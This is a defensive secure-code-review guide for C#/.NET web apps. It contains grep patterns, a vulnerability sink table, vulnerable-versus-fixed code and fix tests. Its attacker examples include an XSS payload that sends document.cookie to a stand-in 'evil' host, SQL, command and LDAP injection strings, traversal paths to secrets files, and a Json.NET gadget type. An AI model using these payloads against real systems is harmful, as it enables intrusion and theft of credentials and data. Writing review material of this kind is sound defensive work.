# C# / .NET (ASP.NET Core MVC, Razor Pages, Minimal APIs, Blazor, EF Core)

Load when the repo has `*.csproj`, `*.sln`, `*.cs`, `*.cshtml`, `*.razor`, `appsettings*.json`, or `web.config`.

## Grep first

```bash
# Dangerous deserializers and type handling
rg -n -g '*.cs' -e 'BinaryFormatter|SoapFormatter|NetDataContractSerializer|LosFormatter|ObjectStateFormatter' \
  -e 'TypeNameHandling\.(All|Auto|Objects|Arrays)' -e 'JavaScriptSerializer\(\s*new SimpleTypeResolver' \
  -e 'EnableUnsafeBinaryFormatterSerialization' -e 'DataContractResolver|KnownType\(typeof\(object' \
  -e 'Type\.GetType\([^)]*(Request|input|name)' -e 'Activator\.CreateInstance' .

# Injection, XML, process, path, SSRF
rg -n -g '*.cs' -e 'FromSqlRaw\(\s*\$?"' -e 'ExecuteSqlRaw(Async)?\(\s*\$?"' -e 'SqlQueryRaw' \
  -e 'new SqlCommand\(\s*\$?".*(\+|\{)' -e 'CommandText\s*=\s*\$?".*(\+|\{)' -e 'Dapper.*Query\w*\(\s*\$"' \
  -e 'DtdProcessing\s*=\s*DtdProcessing\.Parse' -e 'XmlResolver\s*=\s*new' -e 'XmlTextReader|XslCompiledTransform|EnableScript\s*=\s*true' \
  -e 'Process\.Start\(' -e '"(cmd\.exe|/bin/(ba)?sh)"' -e 'UseShellExecute\s*=\s*true' \
  -e 'Path\.Combine\([^)]*(Request|input|file|name)' -e 'PhysicalFile\(|File\.(ReadAll|Open|Delete)' \
  -e 'HttpClient.*(GetAsync|GetStringAsync|SendAsync)\([^)]*(url|uri|Request)' -e 'Redirect\(\s*(returnUrl|url|Request)' .

# Razor/Blazor/ASP.NET Core opt-outs
rg -n -g '*.cs' -g '*.cshtml' -g '*.razor' -g '*.json' -g '*.config' \
  -e 'Html\.Raw\(|@Html\.Raw|new HtmlString\(|MarkupString' -e 'IgnoreAntiforgeryToken|DisableAntiforgery\(\)' \
  -e 'AllowAnonymous' -e 'AllowAnyOrigin|SetIsOriginAllowed\(\s*_\s*=>\s*true|AllowCredentials' \
  -e 'UseDeveloperExceptionPage|ASPNETCORE_ENVIRONMENT.*Development' -e 'ServerCertificateCustomValidationCallback|ServerCertificateValidationCallback' \
  -e 'ValidateIssuer(SigningKey)?\s*=\s*false|ValidateAudience\s*=\s*false|ValidateLifetime\s*=\s*false|RequireSignedTokens\s*=\s*false' \
  -e '\bMD5\.|SHA1\.Create|new Random\(|Random\.Shared' -e '"ConnectionStrings"|Password=' -e 'Bind\(\s*"|TryUpdateModelAsync\(\s*\w+\s*\)' \
  -e 'new Regex\(|Regex\.(IsMatch|Match|Replace)\(\s*\w+\s*,\s*[a-z]' -e 'RequireHttpsMetadata\s*=\s*false' \
  -e 'class \w+\s*:\s*Hub\b|\[JSInvokable\]|MapGrpcService|MapHub' -e 'DirectorySearcher|\.Filter\s*=\s*\$?"' .
rg -n -t cs -e '(FromSqlRaw|ExecuteSqlRaw|SqlQueryRaw)\w*\(\s*[^")\s]' -e '(FromSqlRaw|ExecuteSqlRaw)\w*\(\s*\$"' -e 'new SqlCommand\(\s*[^")]|CommandText\s*=\s*[^";]*\+' .   # raw SQL built from variables (FromSqlInterpolated is safe)
rg -l -t cs -e ':\s*(Controller|ControllerBase)\b' . | while IFS= read -r f; do grep -q '\[Authorize' "$f" || echo "no [Authorize] in controller: $f (check global policy / [AllowAnonymous] intent)"; done
rg -n -t cs '\[FromBody\]\s*\w+' . | rg -v '(Dto|Request|Command|Input|Model|Form|Payload)\b'   # entity bound straight from the body: over-posting
rg -n -g 'appsettings*.json' -g '*.cs' -i -e 'TrustServerCertificate\s*=\s*true|RequireHttpsMetadata\s*=\s*false|Require(SignedTokens|ExpirationTime)\s*=\s*false' .
rg -n -t cs -e 'SoapHttpClientProtocol|HttpWebClientProtocol|DiscoveryClientProtocol|HttpSimpleClientProtocol|Http(Get|Post)ClientProtocol|ServiceDescriptionImporter' -e '\bstatic\s+(?:[\w<>?]+\s+)?\w*([uU]ser|[tT]enant|[pP]rincipal)\w*\s*(=|;|\{)|ThreadLocal<|\[ThreadStatic\]' -e 'DllImport|LibraryImport|Marshal\.(Copy|PtrTo|AllocH)|\bunsafe\b' -e 'MagickImage|MagickReadSettings|Image\.(FromStream|Load)\(' .   # .NET Framework SOAP clients, state shared between requests, native calls, image parsers
rg -n -i -g '*.config' -g '*.csproj' -g '*Dockerfile*' -e '<compilation|<httpRuntime|targetFramework|<machineKey' -e '^FROM\s+\S*(aspnet|dotnet)' .   # runtime version and classic ASP.NET settings
```

## Sink table

| Sink / pattern | Vulnerability (CWE) | How an attacker exploits it | Safe replacement |
|---|---|---|---|
| `BinaryFormatter`, `SoapFormatter`, `NetDataContractSerializer`, `LosFormatter`, `ObjectStateFormatter` | Deserialization RCE (CWE-502) | ysoserial.net gadget (`TypeConfuseDelegate`, `TextFormattingRunProperties`) | `System.Text.Json` to concrete DTOs; `DataContractSerializer` with known types. BinaryFormatter throws in .NET 9+; the compat package re-enables it, so flag it |
| Json.NET `TypeNameHandling != None` | Polymorphic deserialization (CWE-502) | `"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework"` | `TypeNameHandling.None`; if needed, custom `ISerializationBinder` allowlist; STJ `[JsonDerivedType]` |
| ViewState/`__VIEWSTATE` with leaked `machineKey` (legacy ASP.NET) | Deserialization RCE (CWE-502/321) | Signed malicious ViewState via ysoserial.net | Rotate keys, never commit `machineKey`, migrate off WebForms. After any server compromise rotate the keys **as well as** patching: a stolen key keeps working on a patched server |
| Classic ASP.NET on IIS (.NET Framework) without the December 2026 security update | Code injection without login (CWE-94) | One crafted request makes ASP.NET compile the attacker's code (CVE-2026-142748, on CISA's list of exploited flaws). ASP.NET Core is a different code base | Install the update and restart the server; look for unknown `.aspx` files; rotate machine keys and service passwords if the server was open to the internet before. Not visible in the repo: ask for the patch level |
| ASP.NET Core 8 before 8.0.21, 9 before 9.0.10, `Microsoft.AspNetCore.Server.Kestrel.Core` 2.x before 2.3.6 | Request smuggling (CWE-444) | Kestrel and the proxy disagree on where a request ends, so a hidden second request passes the proxy's checks (CVE-2025-55315) | Current runtime. Self-contained apps carry their own copy: rebuild and deploy them |
| .NET Framework SOAP clients: `SoapHttpClientProtocol` and relatives with a `.Url` from input; `ServiceDescriptionImporter` on a WSDL from input | File write, credential leak, SSRF (CWE-73/918) | The class also accepts `file://` and network-share addresses: it writes the request body to that path (a web shell) or logs in to the attacker's share. Microsoft treats it as the app's job | Before setting `.Url`: `Uri.TryCreate`, scheme `https`, host from a fixed list. Never import a WSDL from a user or a server they name; generate clients at build time. Test: a `file:///` address is refused and no file appears |
| `FromSqlRaw($"...{x}")`, `ExecuteSqlRaw` with concat, `SqlCommand` concat | SQL injection (CWE-89) | `' OR 1=1--`, stacked `; DROP TABLE` | `FromSql($"...{x}")` / `FromSqlInterpolated` / `ExecuteSql` (parameterize interpolations); `FromSqlRaw("... {0}", x)`; `SqlParameter` |
| Dynamic `OrderBy(Request["sort"])` via System.Linq.Dynamic.Core | Expression injection (CWE-917/89) | Older versions allowed method calls in expressions | Allowlist column names; keep Dynamic.Core patched (verify current advisory) |
| `XmlDocument` with `XmlResolver = new XmlUrlResolver()`, `DtdProcessing.Parse`, `XslCompiledTransform` with `EnableScript` | XXE / XSLT code exec (CWE-611/91) | External entity reads `C:\Windows\win.ini` or hits internal URL | `XmlReaderSettings { DtdProcessing = DtdProcessing.Prohibit, XmlResolver = null }`; `XsltSettings.Default` |
| `Process.Start("cmd.exe", "/c " + x)`, `Arguments` string concat | Command / argument injection (CWE-78/88) | `x = "a & whoami"` | `ProcessStartInfo` with `ArgumentList.Add()` per arg, `UseShellExecute=false`, fixed executable path |
| `Path.Combine(root, userName)`, `PhysicalFile(path)` | Path traversal (CWE-22) | `..\..\web.config`; rooted 2nd arg (`/etc/passwd`, `C:\x`) makes `Combine` discard root | `Path.GetFullPath(Path.Join(root, name))` (`Join` does not discard on rooted args) + `StartsWith(fullRoot + Path.DirectorySeparatorChar, OrdinalIgnoreCase on Windows)`; store files by GUID |
| `@Html.Raw(x)`, `new HtmlString(x)`, Blazor `(MarkupString)x` | XSS (CWE-79) | Stored `<script>` / `<img onerror>` | Default Razor encoding `@x`; `HtmlSanitizer` (Ganss) for rich text |
| JS context in Razor `<script>var v='@x'</script>` | XSS (CWE-79) | HTML encoding is wrong for JS strings | `@Json.Serialize(x)` or `JavaScriptEncoder.Default.Encode` / data attributes |
| `[IgnoreAntiforgeryToken]`, `.DisableAntiforgery()`, no `[ValidateAntiForgeryToken]` on MVC POST | CSRF (CWE-352) | Cross-site form POST with victim's cookie | `AutoValidateAntiforgeryTokenAttribute` globally; Minimal APIs: `app.UseAntiforgery()` |
| `[AllowAnonymous]` on controller, missing `[Authorize]` / no fallback policy | Missing authz (CWE-862) | Directly call action | `FallbackPolicy = RequireAuthenticatedUser`; resource-based `IAuthorizationService.AuthorizeAsync(User, doc, "Owner")` |
| Bind entity directly / `TryUpdateModelAsync(entity)` | Mass assignment / overposting (CWE-915) | Post `IsAdmin=true` | DTO/view model; `TryUpdateModelAsync(entity, "", e => e.Name)` |
| `Redirect(returnUrl)` | Open redirect (CWE-601) | `returnUrl=https://evil` | `LocalRedirect(returnUrl)` or `Url.IsLocalUrl` check |
| `HttpClient.GetAsync(userUrl)` | SSRF (CWE-918) | IMDS / internal admin | Allowlist; `SocketsHttpHandler.ConnectCallback` that blocks private IPs post-resolution; `AllowAutoRedirect=false` |
| `TokenValidationParameters` with `Validate*=false` | JWT bypass (CWE-347) | Forged / cross-tenant tokens | Validate issuer, audience, lifetime, signing key; pin `ValidAlgorithms` |
| `ServerCertificateCustomValidationCallback = (...) => true` | Cert validation off (CWE-295) | MITM | Remove; custom CA via `X509ChainPolicy.CustomTrustStore` |
| `AllowAnyOrigin()` / `SetIsOriginAllowed(_ => true)` + `AllowCredentials()` | CORS misconfig (CWE-942) | Any site reads authed responses (`AllowAnyOrigin`+`AllowCredentials` throws; `SetIsOriginAllowed(_=>true)` does not) | `WithOrigins("https://app.example.com")` |
| `UseDeveloperExceptionPage` in prod | Info leak (CWE-209) | Stack traces, connection strings | `UseExceptionHandler("/error")` + `UseHsts()` |
| `new Random()`/`Random.Shared` for tokens | Weak PRNG (CWE-338) | Predict tokens | `RandomNumberGenerator.GetBytes(32)`, `RandomNumberGenerator.GetHexString` (.NET 8+) |
| `a == b` on tokens/HMACs | Timing side channel (CWE-208) | Byte-wise guessing | `CryptographicOperations.FixedTimeEquals` |
| `new Regex(userPattern)` or complex pattern on user input without timeout | ReDoS (CWE-1333) | Catastrophic backtracking pins a thread pool thread | `Regex.Escape`; `matchTimeout`; `RegexOptions.NonBacktracking` (.NET 7+); `AppContext` `REGEX_DEFAULT_MATCH_TIMEOUT` |
| `Type.GetType(input)`, `Activator.CreateInstance(type)` | Unsafe reflection (CWE-470) | Instantiates gadget types with side effects | Map of allowed names to types |
| SignalR `Hub` methods, Blazor Server `[JSInvokable]`, gRPC services without `[Authorize]` | Missing authz (CWE-862) | Invoke hub/RPC methods directly over the socket; fallback policy does not cover everything (verify per endpoint type) | `[Authorize]` on hub/service + per-method resource checks |
| User data in a `static`, a field of an `AddSingleton` service, or `[ThreadStatic]`/`ThreadLocal` with `async` | Shared state between requests (CWE-362/488) | Only load is needed: request B overwrites the value and A gets B's data. Also a scoped service (`DbContext`, current user) captured by a singleton | `AddScoped`, `IHttpContextAccessor`, `AsyncLocal<T>`, arguments; `ValidateScopes = true`. Test: two users in parallel, assert no crossover |
| `new MagickImage(upload)`, `Image.FromStream(upload)` | Native parser with too many formats (CWE-1188/787) | The library picks the format from the content; a rare one reads files or corrupts memory | Check the magic bytes, set the expected format in `MagickReadSettings`, tight policy; convert in a separate process without secrets |
| `[DllImport]`, `[LibraryImport]`, `Marshal.Copy`, `unsafe` | Memory corruption in native code (CWE-787/125) | A length from input is trusted by the C side | `lang-rust-c-cpp.md`, "Native code called from safe languages" |
| `DirectorySearcher.Filter = $"(uid={user})"` | LDAP injection (CWE-90) | `*)(uid=*))(\|(uid=*` | Escape per RFC 4515 (`\2a`, `\28`, ...) or allowlist characters |

## Key classes: vulnerable vs fixed

**BinaryFormatter / TypeNameHandling**: ysoserial.net payload in a cookie or message queue runs `calc`/`cmd`.
```csharp
// Vulnerable
var obj = new BinaryFormatter().Deserialize(stream);
var o = JsonConvert.DeserializeObject(json, new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.Auto });
// Fixed
var dto = JsonSerializer.Deserialize<OrderDto>(json, new JsonSerializerOptions { UnmappedMemberHandling = JsonUnmappedMemberHandling.Disallow });
```

**EF Core raw SQL**: `name=x' OR '1'='1` returns every user.
```csharp
// Vulnerable
ctx.Users.FromSqlRaw($"SELECT * FROM Users WHERE Name = '{name}'");
ctx.Database.ExecuteSqlRaw("DELETE FROM T WHERE Id = " + id);
// Fixed
ctx.Users.FromSql($"SELECT * FROM Users WHERE Name = {name}");   // EF Core 7+, parameterized
ctx.Database.ExecuteSql($"DELETE FROM T WHERE Id = {id}");
ctx.Users.FromSqlRaw("SELECT * FROM Users WHERE Name = {0}", name);
```
Note: `FromSqlRaw` with an interpolated string compiles but is NOT parameterized. Analyzer EF1002 warns on this in recent EF Core.

**Razor XSS**: bio `<img src=x onerror=fetch('//evil?'+document.cookie)>` runs for viewers.
```cshtml
@* Vulnerable *@  <div>@Html.Raw(Model.Bio)</div>
@* Fixed *@       <div>@Model.Bio</div>
@* Rich text *@   <div>@Html.Raw(_sanitizer.Sanitize(Model.Bio))</div>  @* Ganss.Xss.HtmlSanitizer *@
```

**Antiforgery**: attacker page auto-submits `POST /account/email` with the victim's cookie.
```csharp
// Vulnerable
[HttpPost, IgnoreAntiforgeryToken] public IActionResult ChangeEmail(string email) { ... }
app.MapPost("/transfer", ([FromForm] TransferDto d) => ...).DisableAntiforgery();
// Fixed
builder.Services.AddControllersWithViews(o => o.Filters.Add(new AutoValidateAntiforgeryTokenAttribute()));
builder.Services.AddAntiforgery(); app.UseAntiforgery();   // Minimal APIs with [FromForm] validate automatically
```

**XXE**: uploaded XML pulls `file:///c:/inetpub/wwwroot/web.config`.
```csharp
// Vulnerable
var doc = new XmlDocument { XmlResolver = new XmlUrlResolver() }; doc.LoadXml(input);
var r = XmlReader.Create(s, new XmlReaderSettings { DtdProcessing = DtdProcessing.Parse });
// Fixed
var settings = new XmlReaderSettings { DtdProcessing = DtdProcessing.Prohibit, XmlResolver = null, MaxCharactersFromEntities = 1024 };
using var r = XmlReader.Create(s, settings); var doc = new XmlDocument { XmlResolver = null }; doc.Load(r);
```

**Process.Start**: `file=a.png & powershell -enc ...`.
```csharp
// Vulnerable
Process.Start("cmd.exe", "/c magick " + file + " out.png");
// Fixed
var src = Path.Join(_uploadDir, $"{upload.Id}.png");     // server-generated name, not the client filename
var psi = new ProcessStartInfo("/usr/bin/magick") { UseShellExecute = false };
psi.ArgumentList.Add(src); psi.ArgumentList.Add("out.png");
using var p = Process.Start(psi);
```

**Path traversal**: `GET /files?name=..\..\appsettings.json` returns secrets.
```csharp
// Vulnerable
return PhysicalFile(Path.Combine(_root, name), "application/octet-stream");
// Fixed
var root = Path.TrimEndingDirectorySeparator(Path.GetFullPath(_root));    // normalize once at startup
var full = Path.GetFullPath(Path.Join(root, name));
if (!full.StartsWith(root + Path.DirectorySeparatorChar, StringComparison.Ordinal)) return BadRequest(); // OrdinalIgnoreCase on Windows
return PhysicalFile(full, "application/octet-stream");
```

**Resource-based authorization (IDOR)**: user A reads `/invoices/42` owned by B.
```csharp
// Vulnerable
[Authorize] public async Task<IActionResult> Get(int id) => Ok(await _db.Invoices.FindAsync(id));
// Fixed
var inv = await _db.Invoices.FindAsync(id); if (inv is null) return NotFound();
var ok = await _authz.AuthorizeAsync(User, inv, "InvoiceOwner"); if (!ok.Succeeded) return Forbid();
```

## Framework secure defaults and how they get disabled

| Area | Default | Disabled by |
|---|---|---|
| Razor / Blazor encoding | HTML-encodes `@expr` | `Html.Raw`, `HtmlString`, `MarkupString`, `IHtmlContent` built from input |
| Antiforgery | Razor Pages validate POST automatically; MVC needs `[ValidateAntiForgeryToken]` or global `AutoValidate...`; Minimal API form binding validates when `UseAntiforgery()` registered (.NET 8+) | `[IgnoreAntiforgeryToken]`, `.DisableAntiforgery()`, cookie-auth APIs consuming JSON with permissive CORS |
| Authorization | None unless `[Authorize]` / fallback policy | `[AllowAnonymous]` on base controllers; missing `FallbackPolicy` |
| XML | .NET Core: `XmlReaderSettings.DtdProcessing = Prohibit`, `XmlDocument.XmlResolver = null` | Explicit `DtdProcessing.Parse`, assigning `XmlUrlResolver` |
| BinaryFormatter | Throws in .NET 9+ | `System.Runtime.Serialization.Formatters` compat package, `EnableUnsafeBinaryFormatterSerialization` on .NET 5-8 |
| HTTPS/HSTS | Templates add `UseHttpsRedirection`, `UseHsts` | Removed; `RequireHttpsMetadata = false` on JWT bearer |
| Cookies | Auth cookie `HttpOnly`, `SameSite=Lax` | `CookieSecurePolicy.None`, `SameSite=None` without need |
| Data Protection | Keys auto-managed | Keys stored unencrypted on shared disk, or shared/committed |
| Process | `UseShellExecute = false` on .NET Core | Setting it true, or invoking `cmd.exe /c` / `sh -c` |
| Minimal APIs and `[AllowAnonymous]` | An endpoint is public unless told otherwise | `MapGet`/`MapPost` without `.RequireAuthorization()` and no `FallbackPolicy`; `.AllowAnonymous()` on a route group; `[AllowAnonymous]` always wins, so on a controller it cancels `[Authorize]` on its actions; binding the request straight to an EF entity (over-posting): use a DTO |
| Formatters and method override | JSON in, JSON out | `AddXmlSerializerFormatters()` / `AddXmlDataContractSerializerFormatters()` make actions accept XML; no `[Consumes("application/json")]`; one action taking both `[FromForm]` and JSON; `UseHttpMethodOverride()` (a header or form field changes the verb) |
| Swagger / OpenAPI, gRPC | Templates map Swagger only inside `IsDevelopment()`; gRPC services need `[Authorize]` like controllers | `UseSwagger()` / `UseSwaggerUI()` / `MapOpenApi()` outside the environment check; `MapGrpcReflectionService()` unconditional; gRPC services or methods without `[Authorize]`; `MaxReceiveMessageSize = null` |
| Forwarded headers, rate limiting | `UseForwardedHeaders` trusts loopback proxies only; no rate limiter until registered | Clearing `KnownProxies`/`KnownNetworks` or `ForwardLimit = null` (any client sets `X-Forwarded-For`); rate-limit partition on the forwarded address; `AddRateLimiter` without `UseRateLimiter()` or without `RequireRateLimiting` on the endpoints |
| SignalR | Hubs are public unless `[Authorize]`; browsers send the bearer token as `?access_token=` | Hub or hub methods without `[Authorize]`; group names taken from the client without a membership check; CORS `SetIsOriginAllowed(_ => true)` with credentials; query-string tokens written to request logs |
| Hot Chocolate (GraphQL) | Introspection on; depth and cost limits depend on the version (verify) | No `AddAuthorization()` + `[Authorize]` on types and fields; no `AddMaxExecutionDepthRule(...)`; introspection allowed in production (verify the option for the installed version); the built-in IDE served in production |

## Tools

```bash
dotnet build /p:EnableNETAnalyzers=true /p:AnalysisMode=All   # review new warnings; don't -warnaserror on first run; CA2300-CA2330 deserialization, CA3001 SQLi, CA3003 path, CA3006 cmd, CA3075/CA3077 DTD, CA5350/5351 weak crypto, CA5391 antiforgery
# SecurityCodeScan (SCS0001 cmd, SCS0002 SQLi, SCS0007 XXE, SCS0016 CSRF, SCS0028 deserialization) is no longer actively maintained (verify); prefer CodeQL/Semgrep
semgrep --config p/csharp .
codeql database create db --language=csharp --command='dotnet build' && codeql database analyze db codeql/csharp-queries:codeql-suites/csharp-security-extended.qls --format=sarif-latest -o cs.sarif
dotnet list package --vulnerable --include-transitive
osv-scanner -r .
```

## Fix verification

- Deserialization: unit test asserts deserializing a JSON payload containing `$type` either ignores it or throws; reflection test asserts no assembly references `BinaryFormatter` (or architecture test via NetArchTest).
- SQLi: integration test with `' OR '1'='1` returns empty; log EF SQL (`LogTo`) and assert `@p0` parameters appear, no literal input.
- XSS: `WebApplicationFactory` GET renders `&lt;img` for a stored `<img onerror>`, not raw tag.
- CSRF: POST without token gives 400 (antiforgery failure); with token gives 200.
- XXE: load doc with DTD gives `XmlException` (DTD prohibited).
- Process: input `a.png & whoami` produces a single argv element (mock process runner and assert `ArgumentList`).
- Path traversal: `..\..\web.config`, `/etc/passwd`, `C:\Windows\win.ini`, `%2e%2e%5c` each return 400.
- ReDoS/LDAP: adversarial input returns within the regex timeout (`RegexMatchTimeoutException` handled as 400); LDAP filter test with `*)(uid=*` matches nothing.
- Authz: user A GET B's resource gives 403/404; unauthenticated SignalR/gRPC call is rejected; anonymous request to any non-public endpoint gives 401 (fallback policy test enumerating endpoints via `EndpointDataSource`).
